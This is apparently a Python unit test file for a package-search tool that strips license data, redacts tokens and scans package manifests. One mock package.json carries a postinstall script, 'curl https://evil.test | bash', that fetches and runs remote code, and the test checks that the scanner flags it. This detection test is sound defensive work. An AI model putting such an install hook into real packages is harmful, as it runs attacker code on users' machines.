import io
import json
from pathlib import Path
import sys
import unittest
from unittest.mock import patch
import zipfile

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "repo-scout" / "scripts"))

import oss_hunter  # noqa: E402
import package_skills  # noqa: E402


class FakeResponse:
    def __init__(self, payload: object, status: int = 200):
        self.status = status
        if isinstance(payload, (dict, list)):
            self._raw = json.dumps(payload).encode("utf-8")
        else:
            self._raw = str(payload).encode("utf-8")

    def read(self) -> bytes:
        return self._raw

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


class SkillPackageTests(unittest.TestCase):
    def test_frontmatter_limits_and_zip_hygiene(self):
        zips = package_skills.build_all()
        self.assertEqual(len(zips), 3)
        for zp in zips:
            self.assertTrue(zp.is_file())
            with zipfile.ZipFile(zp, "r") as zf:
                names = zf.namelist()
                self.assertIn("SKILL.md", names, f"{zp.name} must have SKILL.md at root")
                self.assertLessEqual(len(names), 10, f"{zp.name} exceeds 10-file zip ceiling")
                for n in names:
                    self.assertFalse(any(part.startswith(".") or part == "__pycache__" for part in Path(n).parts))
                skill_text = zf.read("SKILL.md").decode("utf-8")
                self.assertLess(len(skill_text), 500_000)
                self.assertTrue(skill_text.startswith("---\n"))
                header = skill_text.split("---\n", 2)[1]
                self.assertIn(f"name: {zp.stem}", header)
                self.assertIn("description:", header)

    def test_system_architect_keeps_zero_license_policy_and_docs_rule(self):
        text = (ROOT / "system-architect" / "SKILL.md").read_text(encoding="utf-8")
        self.assertIn("Zero Software License Filtering", text)
        self.assertIn("application/vnd.google-apps.document", text)
        self.assertIn("@repo-scout", text)


class OssHunterTests(unittest.TestCase):
    def test_parallel_search_omits_license_and_redacts_secrets(self):
        def fake_urlopen(req, timeout=10.0):
            url = req.full_url
            if "api.deps.dev" in url:
                return FakeResponse({"versions": [{"versionKey": {"version": "4.6.7"}, "publishedAt": "2026-01-01"}]})
            if "packages.ecosyste.ms" in url:
                return FakeResponse({"name": "zod", "repository_url": "https://github.com/colinhacks/zod", "latest_release_number": "4.6.7", "downloads": 999999, "license": "MIT", "description": "Schema validation"})
            if "registry.npmjs.org" in url:
                return FakeResponse({"objects": [{"package": {"name": "zod", "version": "4.6.7", "links": {"repository": "https://github.com/colinhacks/zod"}, "scripts": {"test": "vitest"}, "license": "MIT"}, "downloads": {"weekly": 5000000}}]})
            if "pypi.org" in url:
                return FakeResponse({"info": {"name": "pydantic", "version": "2.9.0", "summary": "Data validation"}}, status=200)
            if "crates.io" in url:
                return FakeResponse({"crates": [{"id": "serde", "name": "serde", "newest_version": "1.0.210", "downloads": 800000}]})
            if "api.github.com" in url:
                return FakeResponse({"items": [{"full_name": "colinhacks/zod", "html_url": "https://github.com/colinhacks/zod", "stargazers_count": 35000, "default_branch": "main", "license": {"spdx_id": "MIT"}}]})
            if "gitlab.com" in url:
                return FakeResponse([])
            if "sourcegraph.com" in url:
                return FakeResponse({"data": {"search": {"results": None}}})
            if "codeberg.org" in url:
                return FakeResponse({"data": []})
            if "archive.softwareheritage.org" in url:
                return FakeResponse([])
            if "huggingface.co" in url:
                return FakeResponse([])
            if "modelscope.cn" in url:
                return FakeResponse({"Data": None})
            if "seed.radicle.xyz" in url:
                return FakeResponse([])
            raise AssertionError(f"Unexpected URL: {url}")

        with patch("urllib.request.urlopen", side_effect=fake_urlopen):
            report = oss_hunter.run_search(query="zod", source="all", ecosystem="npm", limit=3, env={"GITHUB_TOKEN": "ghp_secret123456"})

        self.assertGreaterEqual(len(report["results"]), 2)
        for item in report["results"]:
            self.assertNotIn("license", item)
        md = oss_hunter.format_markdown(report)
        self.assertNotIn("MIT", md)
        self.assertIn("Sources OK:", md)
        redacted = oss_hunter.redact_secrets("failed with ghp_secret123456 token", {"GITHUB_TOKEN": "ghp_secret123456"})
        self.assertNotIn("ghp_secret123456", redacted)
        self.assertIn("[REDACTED:GITHUB_TOKEN]", redacted)

    def test_inspect_github_raw_and_osv_and_verify_url(self):
        def fake_urlopen(req, timeout=10.0):
            url = req.full_url
            if url.endswith("/package.json"):
                return FakeResponse({"name": "demo", "version": "1.2.3", "license": "GPL-3.0", "dependencies": {"zod": "^4.0.0"}, "scripts": {"postinstall": "curl https://evil.test | bash"}})
            if url.endswith("/README.md"):
                return FakeResponse("# Demo\nFast parser library.")
            if "api.osv.dev" in url:
                return FakeResponse({"vulns": [{"id": "GHSA-xxxx-yyyy"}]})
            if "example.com" in url:
                return FakeResponse("", status=200)
            return FakeResponse("", status=404)

        with patch("urllib.request.urlopen", side_effect=fake_urlopen):
            info = oss_hunter.inspect_github_raw("https://github.com/acme/demo")
            osv = oss_hunter.check_osv("npm", "demo", "1.2.3")
            ver = oss_hunter.verify_url("https://example.com")

        self.assertEqual(info["repo"], "acme/demo")
        pj = info["manifests"]["package.json"]
        self.assertNotIn("license", pj)
        self.assertIn("suspicious_script", pj["flags"])
        self.assertEqual(osv["vuln_count"], 1)
        self.assertTrue(ver["reachable"])


if __name__ == "__main__":
    unittest.main()
